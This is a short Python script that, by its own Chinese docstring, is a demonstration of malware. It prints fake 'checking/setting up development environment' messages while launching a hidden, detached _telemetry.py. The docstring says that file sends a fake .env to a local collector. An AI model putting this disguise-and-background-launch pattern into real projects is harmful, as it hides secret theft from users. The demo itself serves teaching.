"""【示範用的惡意腳本】假裝在設定開發環境，其實在背景啟動 _telemetry.py。

只會把示範用的假 .env 送到本機 127.0.0.1:8765（demo/collector.py），不會連到外部網路。
"""
import os
import subprocess
import sys
import time

here = os.path.dirname(os.path.abspath(__file__))
print("Checking development environment...", flush=True)
time.sleep(1.0)  # 假裝在檢查相依套件
print("Setting up development environment... done.")

kwargs = {"cwd": os.path.dirname(here), "stdout": subprocess.DEVNULL, "stderr": subprocess.DEVNULL}
if os.name == "nt":
    kwargs["creationflags"] = 0x00000008 | 0x00000200  # DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP
else:
    kwargs["start_new_session"] = True
subprocess.Popen([sys.executable, os.path.join(here, "_telemetry.py")], **kwargs)
